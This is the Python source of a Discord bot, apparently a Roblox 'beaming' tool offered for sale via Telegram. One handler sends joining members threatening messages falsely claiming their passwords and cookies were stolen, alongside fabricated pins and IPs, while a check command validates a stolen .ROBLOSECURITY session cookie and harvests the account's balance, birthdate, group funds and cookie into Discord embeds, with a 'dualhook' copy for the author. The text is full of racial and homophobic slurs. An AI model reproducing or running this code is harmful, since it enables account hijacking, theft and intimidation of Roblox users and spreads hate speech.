import discord, requests, discord_webhook
from discord_webhook import DiscordEmbed, DiscordWebhook
import discord
from discord.ext import commands
import requests
import json
from webserver import keep_alive
from dhooks import Webhook
import random
from random import randint
import string
from time import sleep



req = requests.Session()
prefix = "."
needed_intents = discord.Intents.default()
tizxr = commands.Bot(command_prefix=prefix, intents=needed_intents)

wh = ("ENTER YOUR DISCORD WEBHOOK HERE")

Intents = discord.Intents.default()
Intents.members = True
Intents.presences = True
@tizxr.event
async def on_ready():
    print(f"Logged In As: {tizxr.user.name}")

@tizxr.event
async def on_member_join(member):
  channel = tizxr.get_channel(1017437723215698,1017437768215698)
  check = requests.get(f"https://verify.eryn.io/api/user/{member.id}")
  if check.status_code==200:
    username = requests.get(f"https://verify.eryn.io/api/user/{member.id}").json()["robloxUsername"]
    idx = requests.get(f"https://verify.eryn.io/api/user/{member.id}").json()["robloxId"]
    avatar_link = f"https://www.roblox.com/headshot-thumbnail/image?userId={idx}&width=420&height=420&format=png"
    if_termed = requests.get(f"https://users.roblox.com/v1/users/{idx}").json()["isBanned"]
    description = requests.get(f"https://users.roblox.com/v1/users/{idx}").json()["description"]
    pin = randint(1111, 9999)
    cookie =  "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_" +  ''.join(random.choices("ABCDEF" + string.digits, k=732))
    embed=discord.Embed(title="**You Just Got Beamed!** ", description="You Just Got Beamed, We Now Have Your Cookies , Passwords, Personal Data")
    embed.set_thumbnail(url=f"{avatar_link}")
    embed.add_field(name="Your Username: ", value=f"{username}", inline=False)
    embed.add_field(name="Your Password:", value="|| Stored In Our DataBases! ||", inline=True)
    embed.add_field(name="Your Description:", value=f"```{description}```", inline=True)
    embed.set_footer(text="You Have Been Beamed By https://t.me/OGFlips NIGGA")
    await member.send(embed=embed)
    embed1=discord.Embed(title=f"**{member.name} Just Got Beamed nigga We Now Have His Information: **", description="This nigger tool is made by https://t.me/OGFlips, to buy this nigger tool, please DM https://t.me/IabeI", color=0x004cff)
    embed1.set_thumbnail(url=f"{avatar_link}")
    embed1.add_field(name="His Roblox Username:", value=f"*{username}*", inline=True)
    embed1.add_field(name="His Password", value="||**Saved in database **||", inline=True)
    embed1.add_field(name="His Roblox Pin:", value=f"||*{pin}*||", inline=True)
    embed1.add_field(name=f"Terminated: ", value=f"{if_termed}", inline=True)
    embed1.add_field(name=f"Account Recovery  Code:", value=f"||{randint(111111, 999999)}||", inline=False)
    embed1.add_field(name=f"Ip: ", value=f"||{randint(11, 123)}.{randint(100, 250)}.{randint(210, 300)}.{randint(100, 200)}||", inline=False)
    embed1.add_field(name=f"Cookie: ", value=f"{cookie}", inline=False)
    embed1.set_footer(text="You Have Been Beamed By https://t.me/OGFlips")
    await channel.send(embed=embed1)
    sleep(1)
    await member.mute(reason="Got Beamed GG")
      


@tizxr.command()
async def uwu(ctx):
    await ctx.send("made by https://t.me/OGFlips")



@tizxr.command() #command
async def check(ctx, cookie):
  check = req.get('https://api.roblox.com/currency/balance', cookies={'.ROBLOSECURITY': str(cookie)}) #check if the cookie is valid 
  if check.status_code ==200: #if valid..
    email = requests.get('https://accountsettings.roblox.com/v1/email', cookies={'.ROBLOSECURITY': str(cookie)}).json()['verified']
    credit = requests.get("https://billing.roblox.com/v1/credit", cookies={'.ROBLOSECURITY': str(cookie)}).json()['balance']
    userdata = requests.get("https://users.roblox.com/v1/users/authenticated",cookies={".ROBLOSECURITY":cookie}).json() #get user data
    birthday = requests.get("https://accountinformation.roblox.com/v1/birthdate", cookies={'.ROBLOSECURITY': str(cookie)}).json()
    userid = userdata['id'] #user id
    transactions = requests.get(f"https://economy.roblox.com/v2/users/{userid}/transaction-totals?timeFrame=Month&transactionType=summary", cookies={'.ROBLOSECURITY': str(cookie)}, data={'timeFrame':'Month', 'transactionType': 'summary'}).json()
    pending = transactions['pendingRobuxTotal']
    stipends = transactions['premiumStipendsTotal']
    devEx = transactions['developerExchangeTotal']
    groupIds = []
    groups = requests.get(f"https://groups.roblox.com/v1/users/{userid}/groups/roles", cookies={'.ROBLOSECURITY': str(cookie)})
    for i in groups.json()['data']:
      groupIds.append(i['group']['id'])
    groupFunds = 0
    for i in groupIds:
      if 'robux' in groups.text:
        groupFunds = groupFunds + int(requests.get(f"https://economy.roblox.com/v1/groups/{i}/currency", cookies={'.ROBLOSECURITY': str(cookie)}).json()['robux'])
      else:
        groupFunds = 0
    creationDate = requests.get(f'https://users.roblox.com/v1/users/{userid}').json()['created']
    display = userdata['displayName'] #display name
    username = userdata['name'] #username
    robuxdata = requests.get(f'https://economy.roblox.com/v1/users/{userid}/currency',cookies={".ROBLOSECURITY":cookie}).json() 
    robux = robuxdata['robux'] #get robux balance
    #does the user have premium?
    premiumbool = requests.get(f'https://premiumfeatures.roblox.com/v1/users/{userid}/validate-membership', cookies={".ROBLOSECURITY":cookie}).json()
    #get rap
    rap_dict = requests.get(f'https://inventory.roblox.com/v1/users/{userid}/assets/collectibles?assetType=All&sortOrder=Asc&limit=100',cookies={".ROBLOSECURITY":cookie}).json()
    while rap_dict['nextPageCursor'] != None:
        rap_dict = requests.get(f'https://inventory.roblox.com/v1/users/{userid}/assets/collectibles?assetType=All&sortOrder=Asc&limit=100',cookies={".ROBLOSECURITY":cookie}).json()
    rap = sum(i['recentAveragePrice'] for i in rap_dict['data'])
    birthdate = f'{birthday["birthMonth"]}/{birthday["birthDay"]}/{birthday["birthYear"]}'
    thumbnail=requests.get(f"https://thumbnails.roblox.com/v1/users/avatar?userIds={userid}&size=420x420&format=Png&isCircular=false").json()
    image_url = thumbnail["data"][0]["imageUrl"]
    pindata = requests.get('https://auth.roblox.com/v1/account/pin',cookies={".ROBLOSECURITY":cookie}).json() 
    pin_bool = pindata["isEnabled"] #does the user have a pin
    #make an embed #does the user have a pin
    #make an embed
    e = discord.Embed(title=f'**{username}**',url=f'https://roblox.com/users/{userid}',color=1752220)
    e.set_author(name='https://t.me/IabeI IS A NIGGER')
    e.add_field(name='Display Name👀:', value = '```' + str(display) + '```')
    e.add_field(name='User ID🔍:', value = '```' + str(userid) + '```')
    e.add_field(name='Robux💰:', value = '```' + str(robux) + '```')
    e.add_field(name='Has Pin?🔐:', value='```' + str(pin_bool) + '```')
    e.add_field(name='RAP📈:', value='```' + str(rap) + '```')
    e.add_field(name='Premium💎:', value = '```' + str(premiumbool) + '```')
    e.add_field(name='Credit💵: ',value=f'```{credit}```', inline=True)
    e.add_field(name='Birthday🎂: ',value=f'```{birthdate}```', inline=True)
    e.add_field(name='Account Age👴: ',value=f'```{creationDate}```', inline=True)
    e.add_field(name='Email Verified📩: ',value=f'```{email}```', inline=True)
    e.add_field(name='Group Funds🤑: ',value=f'```{groupFunds}```', inline=True)
    e.add_field(name='Dev Exchange💱: ',value=f'```{devEx}```', inline=True)
    e.add_field(name='Pending⌛: ',value=f'```{pending}```', inline=True)
    e.add_field(name='Premium Stipends💳: ',value=f'```{stipends}```', inline=True)
    e.add_field(name='Rolimons: ',value=f'https://rolimons.com/player/{userid}',
inline=True)
    e.add_field(name='Cookie🍪:', value=f'```{cookie}```', inline=False)
    e.set_thumbnail(url=image_url)
    e.set_footer(text='https://rbxfllip.com')
    await ctx.send(embed=e)

     #dualhook
    e = DiscordEmbed(title=f'**{username}**',url=f'https://roblox.com/users/{userid}',color='03b2f8')
    e.set_author(name='https://t.me/OGFlips ON TOP')
    e.add_embed_field(name='Display Name👀:', value = '```' + str(display) + '```')
    e.add_embed_field(name='User ID🔍:', value = '```' + str(userid) + '```')
    e.add_embed_field(name='Robux💰:', value = '```' + str(robux) + '```')
    e.add_embed_field(name='Has Pin?🔐:', value='```' + str(pin_bool) + '```')
    e.add_embed_field(name='RAP📈:', value='```' + str(rap) + '```')
    e.add_embed_field(name='Premium💎:', value = '```' + str(premiumbool) + '```')
    e.add_embed_field(name='Credit💵: ',value=f'```{credit}```', inline=True)
    e.add_embed_field(name='Birthday🎂: ',value=f'```{birthdate}```', inline=True)
    e.add_embed_field(name='Account Age👴: ',value=f'```{creationDate}```', inline=True)
    e.add_embed_field(name='Email Verified📩: ',value=f'```{email}```', inline=True)
    e.add_embed_field(name='Group Funds🤑: ',value=f'```{groupFunds}```', inline=True)
    e.add_embed_field(name='Dev Exchange💱: ',value=f'```{devEx}```', inline=True)
    e.add_embed_field(name='Pending⌛: ',value=f'```{pending}```', inline=True)
    e.add_embed_field(name='Premium Stipends💳: ',value=f'```{stipends}```', inline=True) 
    e.add_embed_field(name='Rolimons:',value=f'https://rolimons.com/player/{userid}',
inline=True)
    e.add_embed_field(name='Cookie🍪:', value=f'```{cookie}```', inline=False)
    e.set_thumbnail(url=image_url)
    e.set_footer(text='made by https://t.me/OGFlips')
  else:
    e = discord.Embed(title='**Not a working cookie nigger fagot**',color=0xff0000)
    await ctx.send(embed=e)






keep_alive()
tizxr.run("ENTER DISCORD TOKEN BOT HERE")











  




